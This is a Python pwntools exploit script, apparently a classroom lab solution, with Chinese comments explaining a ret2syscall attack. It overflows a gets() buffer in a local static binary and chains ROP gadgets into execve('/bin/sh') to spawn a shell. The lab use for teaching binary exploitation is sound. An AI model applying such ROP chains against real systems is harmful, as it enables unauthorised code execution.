#!/usr/bin/env python3
# 实验 2A 课堂例题 ret2syscall 的 exp
#
# 思路：gets() 溢出；程序是静态链接的，用 ROPgadget 在其中找指令片段，
#       拼出 execve("/bin/sh", NULL, NULL)：
#           eax = 0xb（execve 的系统调用号）
#           ebx = "/bin/sh" 的地址，ecx = 0，edx = 0
#           int 0x80
#
# 约束：输入由 gets() 读入，payload 里不能有换行符 0x0a，否则会被截断。
#       所以片段的地址里不能出现 0x0a（筛选方法见 ../tools/find_gadgets.py）。
#
# 运行：python exp.py
from pwn import *

context.arch = 'i386'
context.log_level = 'info'

# ---- ROPgadget --binary ret2syscall --depth 20 的结果中，地址不含 0x0a / 0x00 的片段 ----
pop_ecx_ret = 0x0805E9B4         # pop ecx ; add al, 0xf6 ; ret
pop_ebx_ret = 0x0804901E         # pop ebx ; ret
xor_edx_ret = 0x08054C25         # xor edx, edx ; mov eax, edx ; ret
lea_eax_ret = 0x080671DE         # lea eax, [edx + 0xb] ; ret
int_0x80 = 0x08049B72            # int 0x80
bin_sh_addr = 0x080B7008         # "/bin/sh" 字符串

# 说明：课件里的二进制用的是老版本 glibc，直接就有 "pop eax ; ret" 和
# "pop edx ; pop ecx ; pop ebx ; ret"。这里的 glibc 2.36 中：
#   - 唯一的 "pop eax ; ret" 地址是 0x080b310a，含 0x0a，不能用；
#   - 没有 "pop edx ; ... ; ret"。
# 于是换成上面的组合：edx 清零的同时 eax 也为 0，再用 lea 让 eax 变成 11。

# 缓冲区首地址到返回地址的距离：缓冲区位于 [ebp-0x64]，再加 4 字节保存的 ebp
offset = 0x64 + 4

payload = b'A' * offset
payload += p32(pop_ecx_ret) + p32(0)             # ecx = 0  (argv)，顺便改了 al
payload += p32(pop_ebx_ret) + p32(bin_sh_addr)   # ebx = "/bin/sh"
payload += p32(xor_edx_ret)                      # edx = 0  (envp)，同时 eax = 0
payload += p32(lea_eax_ret)                      # eax = edx + 0xb = 11 (execve)
payload += p32(int_0x80)                         # 触发系统调用
assert b'\n' not in payload, 'payload 中不能有换行符'

sh = process('./ret2syscall')
sh.recvuntil(b'What do you plan to do?')
sh.sendline(payload)
sh.interactive()
